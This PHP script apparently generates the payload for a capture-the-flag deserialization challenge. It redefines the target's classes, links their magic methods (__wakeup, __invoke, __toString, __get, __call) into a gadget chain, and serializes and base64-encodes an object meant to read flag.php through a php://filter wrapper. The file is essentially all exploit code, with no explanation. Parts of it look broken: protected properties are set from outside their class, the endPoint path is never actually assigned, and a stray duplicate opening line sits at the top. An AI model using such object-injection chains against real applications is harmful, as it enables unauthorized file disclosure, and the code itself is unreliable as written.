<?php
echo("1");
<?php
class startPoint{
    public $direction;
    function __wakeup(){
        echo "gogogo出发咯 ";
        $way = $this->direction;
        return $way();
    }
}
class Treasure{
    protected $door;
    protected $chest;
    function __get($arg){
        echo "拿到钥匙咯，开门！ ";
        $this -> door -> open();
    }
    function __toString(){
        echo "小羊真可爱! ";
        return $this -> chest -> key;
    }
}
class SaySomething{
    public $sth;
    function __invoke()
    {
        echo "说点什么呢 ";
        return "说： ".$this->sth;
    }
}
class endPoint{
    private $path;
    function __call($arg1,$arg2){
        echo "到达终点！现在尝试获取flag吧"."<br>";
        echo file_get_contents($this->path);
    }
}
$payload = new startPoint();
$payload ->direction = new SaySomething();
$payload ->direction ->sth = new Treasure();
$flag="php://filter/convert.base64-encode/resource=flag.php";
$payload ->direction ->sth ->chest = new Treasure();
$payload ->direction ->sth ->chest ->door = new endPoint($flag);

echo base64_encode(serialize($payload));

?>
